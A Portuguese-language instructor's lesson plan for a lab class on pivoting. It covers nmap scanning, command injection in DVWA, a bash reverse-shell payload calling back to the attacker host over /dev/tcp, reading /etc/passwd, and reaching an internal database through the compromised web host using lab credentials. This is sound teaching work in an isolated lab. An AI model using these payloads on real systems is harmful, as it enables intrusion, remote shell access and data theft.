# AULA — Pivoting

**Duração:** 1h45 · **Pré-requisito:** AULA Segmentação · **Cenário:** `pivoting-basico`

Gancho direto da aula passada:

> "Vocês descobriram que o `app` é a ponte. Na próxima aula a gente não vai ter
> painel para arrastar nada: vocês vão entrar no `app` e usar ele para
> alcançar o banco, do jeito que um atacante faria. Isso tem nome — chama-se
> **pivoting**."

Hoje é essa aula. A diferença central para a passada: lá, quem cruzava a
fronteira era o instrutor, pelo painel — uma ação de administrador. Hoje,
ninguém vai arrastar nada. A turma vai **ganhar** a passagem explorando uma
aplicação vulnerável, e é esse ganho — não uma conexão de rede dada de
graça — que dá nome ao pivoting.

> **Antes de começar:** confirme que a imagem `vulnerables/web-dvwa` já foi
> puxada no host (`docker pull vulnerables/web-dvwa`) — subir o lab com a
> turma toda esperando o download não é bom momento para descobrir isso.
> Suba você mesmo um `pivoting-basico` antes da aula e valide os três passos
> técnicos da seção **Apoio ao instrutor** — em especial o payload de shell
> reverso e se `mysql` está mesmo disponível dentro do `web`. São os dois
> pontos do roteiro com maior chance de variar entre versões da imagem.

**A ideia que a aula precisa deixar plantada:** pivoting não é uma ferramenta
nova. É continuar sendo você mesmo — mas de dentro de outra máquina.

---

## Mapa de tempo

| Tempo | Bloco | O que acontece |
|---|---|---|
| 0:00 – 0:10 | Abertura | Retomada do gancho e a régua do dia |
| 0:10 – 0:25 | Reconhecimento | `nmap` do `kali`, e o banco continua invisível |
| 0:25 – 0:55 | A porta da frente | Achar e provar a injeção de comando no DVWA |
| 0:55 – 1:15 | O shell de verdade | Sair de "a aplicação executa meu comando" para "eu tenho um terminal lá dentro" |
| 1:15 – 1:20 | Pausa | — |
| 1:20 – 1:40 | O pivô | De dentro do `web`, alcançar o `db` que o `kali` nunca alcançou |
| 1:40 – 1:45 | Fechamento | Nomear os conceitos e o gancho para a próxima |

---

## 0:00 – 0:10 · Abertura

**Objetivo:** transformar o gancho da aula passada em uma tarefa concreta.

> "Semana passada o `app` foi o host de dois pés — a única ponte entre a rede
> pública e a privada. Vocês perguntaram: 'se eu fosse invadir, atacaria
> ele.' Hoje é isso. Só que o `app` de hoje tem nome — `web` — e ele não vai
> se conectar a lugar nenhum a seu pedido. Vocês vão ter que convencê-lo a
> fazer isso por vocês."

Peça que subam o lab `pivoting-basico` e abram o terminal do nó `kali`.
**Ninguém abre o terminal do `web` ou do `db` pelo painel hoje** — não porque
não dá, mas porque abrir o terminal deles pelo painel é fazer batota: um
atacante de verdade não tem esse botão. Diga isso com todas as letras, porque
a tentação de espiar é grande e o exercício só ensina alguma coisa se for
resistida.

> **Nota:** guarde a régua da aula em uma frase, para repetir sempre que
> alguém quiser atalho: **"tudo que vocês fizerem no `web` ou no `db` de hoje
> em diante só pode vir de dentro do `kali`."**

---

## 0:10 – 0:25 · Reconhecimento

**Objetivo:** repetir o gesto de sempre e confirmar, com uma ferramenta séria,
o que a aula passada já provou com `ping`.

No `kali`:

```bash
nmap -sn 10.10.1.0/24
```

**O que aparece:** o roteador da rede e um host — o `web`. Nada além disso.
Igual à aula passada: a rede é pequena, e quem responde é quem está nela.

Agora, o teste que fecha o assunto da aula anterior de vez — tentem alcançar
qualquer coisa na faixa interna, que ninguém sequer sabe qual IP tem ainda:

```bash
nmap -sn 10.10.2.0/24
```

**O que acontece:** `nmap` desiste na hora, `failed to determine route` para
cada alvo, `0 hosts scanned`. Mesma mensagem, mesmo motivo da aula passada —
o `kali` só tem uma interface, numa rede só, e o `db` está em outra que nem
existe do ponto de vista dele.

> "Então: existe uma segunda rede, e nós não temos rota para ela. É
> exatamente onde a aula de hoje começa. A pergunta não é mais 'onde está o
> banco' — é **'quem tem uma rota até lá, e como eu empresto a rota dele'**."

Escaneie as portas do `web`, que é o único alvo que existe do ponto de vista
do `kali`:

```bash
nmap -sV -p- 10.10.1.2
```

(troque pelo IP real mostrado no `nmap -sn`). **O que aparece:** porta `80`
aberta, um servidor HTTP. Uma porta só — o resto do host é opaco por enquanto.

---

## 0:25 – 0:55 · A porta da frente

**Objetivo:** sair de "tem um site aqui" para "esse site executa o que eu
mando".

Abram o navegador no endereço público do lab — `https://dvwa-<slug>.labs.dominio.com`
(o painel mostra o link exato). É a mesma faixa `10.10.1.0/24` por dentro, só
que chegando por fora, pelo Traefik — vale marcar que o exercício de hoje
também poderia ter sido feito inteiramente de dentro do `kali`, com `curl`;
o navegador é só mais confortável para o primeiro contato.

**Passos de configuração (fazer uma vez):**

1. Tela de **setup** do DVWA — botão "Create / Reset Database". Sem isso o
   site carrega em branco ou com erro de SQL, e a turma inteira vai achar que
   quebrou o lab.
2. Login: `admin` / `password`.
3. Menu **DVWA Security** → nível **Low**. Sem isso os módulos de hoje vêm
   com sanitização e nada do que segue funciona. É o análogo, em aplicação,
   do que uma rede sem segmentação é em infraestrutura — e vale o paralelo em
   voz alta.

Vão ao módulo **Command Injection**. É um formulário de "ping": digita um IP,
o site executa `ping` nele e mostra a saída.

**Primeiro, o uso normal:**

```
127.0.0.1
```

Aparece a saída de um `ping` de verdade. Pergunte:

> "Se essa página só está montando um comando `ping` e rodando no servidor —
> o que mais eu posso colocar além de um IP?"

**Agora a injeção**, no mesmo campo:

```
127.0.0.1 && whoami
```

**O que acontece:** a saída do `ping` normal, e logo abaixo, um nome de
usuário — `www-data`, quase certamente. Esse nome não veio do `ping`. Veio de
um segundo comando que o formulário nunca deveria ter deixado rodar.

> **Nota:** este é o momento central do bloco. Pergunte antes de explicar:
> "de onde veio essa segunda linha?" Deixe alguém perceber que o campo de
> texto virou uma linha de comando emprestada.

Confirmem com mais um comando, agora pedindo algo que só existe dentro do
servidor:

```
127.0.0.1 && cat /etc/passwd
```

A lista de usuários do sistema do `web` aparece na tela do navegador. Feche o
bloco nomeando o que aconteceu:

> "Vocês não quebraram senha nenhuma. O site tinha um formulário que monta um
> comando de sistema com o que vocês digitam, sem checar o que é. Isso se
> chama **injeção de comando**, e é a porta da frente de hoje."

---

## 0:55 – 1:15 · O shell de verdade

**Objetivo:** trocar "eu executo um comando por vez, e vejo a saída na tela"
por "eu tenho um terminal contínuo dentro do `web`".

Rodar comando por comando pela página é lento e cada um decide sozinho. A
correção é abrir um canal que fica no ar. No `kali`, primeiro deixem um
ouvinte pronto:

```bash
nc -lvnp 4444
```

Agora, de volta ao campo de Command Injection do DVWA, o payload que devolve
um terminal para o `kali` — troque `IP_DO_KALI` pelo endereço que o `nmap`
mostrou no início da aula:

```
127.0.0.1 && bash -c 'bash -i >& /dev/tcp/IP_DO_KALI/4444 0>&1'
```

**O que acontece:** a página do DVWA fica girando (ela está esperando o
`ping`, que nunca vai terminar sozinho) — e no terminal do `kali`, onde o
`nc` estava esperando, aparece uma conexão. Digite `whoami`, `hostname`,
`ip addr` nesse terminal novo.

> **O que é isso, exatamente:** o `bash` dentro do `web` abriu, ele mesmo, uma
> conexão de saída até o `kali` na porta 4444, e entregou um terminal
> interativo do outro lado. Não existe "software de invasão" rodando —
> é o `bash` que já estava lá, fazendo exatamente o que qualquer script de
> automação faz: abrir uma conexão de rede. **Living off the land**: usar só
> o que já está instalado no alvo.

Confirme com a turma o que mudou de verdade:

> "Vocês não estão mais mandando um comando de cada vez por um formulário
> lento. Vocês têm um terminal. É o `web`, de dentro, o tempo todo — até
> alguém fechar essa conexão."

`ip addr` nesse terminal novo mostra **duas** interfaces — exatamente como o
`app` da aula passada. A diferença é que desta vez ninguém entregou de graça:
vocês pegaram.

> **Se o payload não voltar:** confira, nesta ordem — (1) o IP do `kali` está
> certo (ele muda a cada lab); (2) o `nc -lvnp 4444` está mesmo escutando
> *antes* de enviar o payload; (3) o campo do DVWA está mesmo em nível
> **Low** — em Medium a sanitização barra o `&&`. Peça para provarem de novo
> com `&& whoami` isolado antes de tentar o shell inteiro.

---

## 1:15 – 1:20 · Pausa

---

## 1:20 – 1:40 · O pivô

**Objetivo:** o momento que dá nome à aula — usar o terminal ganho no `web`
para alcançar o que o `kali` nunca alcançou.

No terminal reverso (dentro do `web`):

```bash
ip route
```

**O que aparece:** duas rotas, uma para cada rede — igual ao `app` da aula
passada, só que desta vez é a turma quem está olhando de dentro, não o
instrutor descrevendo de fora.

Testem o alcance ao `db`. Sem saber o IP exato ainda, um jeito direto de
provar que a porta do banco está aberta **sem depender de nenhum binário
extra instalado no `web`** — só `bash`:

```bash
(exec 3<>/dev/tcp/db/3306 && echo "porta aberta") 2>/dev/null || echo "porta fechada"
```

**O que acontece:** `porta aberta`. `db` é o nome de rede do nó — o mesmo
mecanismo de apelido que a aula de segmentação usou para o `banco`. E note:
esse teste, rodado do `kali`, teria dito `Network is unreachable` na hora —
é a mesma fronteira da semana passada, só que agora vista do lado de dentro.

> "Reparem no que aconteceu: o `kali` continua sem rota nenhuma até
> `10.10.2.0/24`. Nada mudou lá. **Vocês não abriram um caminho novo — vocês
> estão emprestando o caminho que o `web` sempre teve.** Isso é pivoting: a
> rota nunca foi sua, mas o acesso que você ganhou a usa como se fosse."

**Se `mysql` estiver disponível dentro do `web`** (confirme antes da aula —
imagens LAMP costumam trazer o cliente para a própria aplicação se conectar
ao banco):

```bash
mysql -h db -u root -p'senha-fraca' dvwa -e "SHOW TABLES;"
```

Mostra as tabelas do próprio DVWA — a prova final de que o pivô chegou até o
dado. **Se não estiver disponível**, o teste de porta acima já é suficiente
para o argumento da aula; diga isso sem rodeio em vez de forçar uma
ferramenta que não está lá. A aula é sobre a rota, não sobre o cliente MySQL.

Feche o bloco perguntando:

> "O `kali` ganhou alguma coisa nova nesse processo?"

A resposta é não — e é o ponto. Só o `web`, o host de dois pés, sempre teve o
caminho. O `kali` só passou a **usar** um terminal que roda dentro dele.

---

## 1:40 – 1:45 · Fechamento

**Objetivo:** nomear o que a turma fez, para virar vocabulário utilizável.

- **Injeção de comando** — um formulário que monta um comando de sistema com
  entrada do usuário sem checar o que é.
- **Shell reverso** — o alvo é quem abre a conexão de volta para o atacante,
  em vez do atacante conectar nele. Contorna a regra de que só quem tem rota
  consegue chegar: a conexão sai de dentro, não entra de fora.
- **Living off the land** — usar ferramentas que já existem no alvo (`bash`,
  aqui) em vez de instalar algo novo, que deixaria rastro e poderia nem ser
  possível numa rede sem saída.
- **Pivoting** — usar o acesso a uma máquina de dois pés para alcançar uma
  rede que, sozinho, você não alcança. A rota nunca foi sua; o acesso que
  você ganhou é que a usa.

Três perguntas de verificação, respondidas em voz alta pela turma:

1. Qual foi a vulnerabilidade real — no `db`, no `web`, ou em nenhum dos
   dois?
2. Por que o `kali` continua sem rota para `10.10.2.0/24` mesmo depois de
   tudo isso?
3. O que teria impedido este ataque inteiro, lá no início?

Na terceira pergunta, deixe a turma chegar sozinha em: nível de segurança do
DVWA em vez de Low; sanitização da entrada; e — o ponto que amarra com a
aula passada — **`web` não precisava ter um pé na rede interna para servir
uma página**. A segmentação da semana passada não é só sobre quem alcança
quem; é sobre limitar o dano de exatamente isto que aconteceu hoje.

**Gancho para a próxima aula:**

> "Hoje vocês entraram por uma porta. Só uma. Na próxima aula tem duas
> aplicações e um catálogo inteiro de portas possíveis — o **Top 10 da
> OWASP** — e o exercício é achar qual delas está aberta em cada uma, sem
> ninguém apontar de antemão."

---

## Apoio ao instrutor

### Comandos de bolso

```bash
nmap -sn 10.10.1.0/24                       # kali: quem está na dmz
nmap -sV -p- IP                             # kali: portas do alvo
nc -lvnp 4444                                # kali: ouvinte do shell reverso
127.0.0.1 && whoami                          # DVWA Command Injection: prova
127.0.0.1 && bash -c 'bash -i >& /dev/tcp/IP_KALI/4444 0>&1'   # shell reverso
ip route                                     # dentro do web: as duas rotas
(exec 3<>/dev/tcp/db/3306 && echo aberta) 2>/dev/null || echo fechada  # prova de pivô sem depender de binário extra
mysql -h db -u root -p'senha-fraca' dvwa -e "SHOW TABLES;"      # bônus, se disponível
```

### Faixas do cenário

| Rede | Faixa | Quem mora nela |
|---|---|---|
| `dmz` | `10.10.1.0/24` | `kali`, `web` |
| `interna` | `10.10.2.0/24` | `web`, `db` |

Credenciais do cenário: DVWA `admin` / `password`; MySQL `root` /
`senha-fraca`, banco `dvwa`. Os IPs finais mudam a cada lab — confirme no
painel antes de ditar qualquer endereço.

### Saídas exatas, para você reconhecer de relance

| Comando | Onde | Resultado |
|---|---|---|
| `nmap -sn 10.10.1.0/24` | `kali` | roteador + `web`, nada além |
| `nmap -sn 10.10.2.0/24` | `kali` | `failed to determine route`, 0 hosts |
| `127.0.0.1 && whoami` | DVWA (navegador) | saída do ping + `www-data` |
| shell reverso | `nc` no `kali` | conexão nova, prompt do `web` |
| `ip route` | dentro do `web` | duas rotas, uma por rede |
| teste de porta `/dev/tcp` | dentro do `web`, contra `db:3306` | `porta aberta` |
| mesmo teste | `kali`, direto contra `db` | nunca chega a rodar — sem rota |

### Se der errado

**"A página do DVWA carrega em branco ou com erro de SQL."** Faltou o passo
de setup — voltem a `/setup.php` e cliquem em "Create / Reset Database".

**"A injeção `&& whoami` não faz nada, só mostra erro do ping."** Nível de
segurança não está em Low. Confira em **DVWA Security**.

**"O shell reverso não chega."** Nesta ordem: o IP do `kali` no payload está
certo (muda por lab); o `nc -lvnp 4444` foi iniciado *antes* de enviar o
payload; o security level é Low. Peça para reconfirmarem com `&& whoami`
isolado antes de tentar o payload inteiro de novo.

**"`mysql -h db ...` diz `command not found`."** A imagem do `web` não traz o
cliente MySQL. Não é erro de vocês nem do lab — use o teste de porta via
`/dev/tcp`, que não depende de nenhum binário extra, como prova do pivô.

**"Alguém abriu o terminal do `web` ou do `db` direto pelo painel, achando
atalho."** Não é falha técnica, mas mata o exercício: sem o shell reverso a
turma nunca sente o que é *ganhar* o acesso em vez de recebê-lo. Peça para
fechar esse terminal e refazer pelo caminho da injeção.

### O que costuma dar errado na condução

- **Deixar alguém abrir terminal direto no `web` ou no `db` pelo painel.**
  Avise no bloco 1, e vigie — é a trapaça mais tentadora do dia.
- **Pular a demonstração do uso normal do Command Injection antes da
  injeção.** Sem ver o `ping` legítimo primeiro, a turma não entende que o
  formulário estava, de fato, montando um comando de sistema.
- **Enviar o payload do shell reverso antes do `nc` estar escutando.** A
  conexão morre na hora e parece que "não funcionou", quando só faltou
  ordem.
- **Confundir "porta fechada" com "não tentei ainda".** No teste de
  `/dev/tcp` contra `db` a partir do `kali`, o comando nem chega a tentar —
  vale reforçar que é a mesma ausência de rota da aula passada, não uma
  porta filtrada.
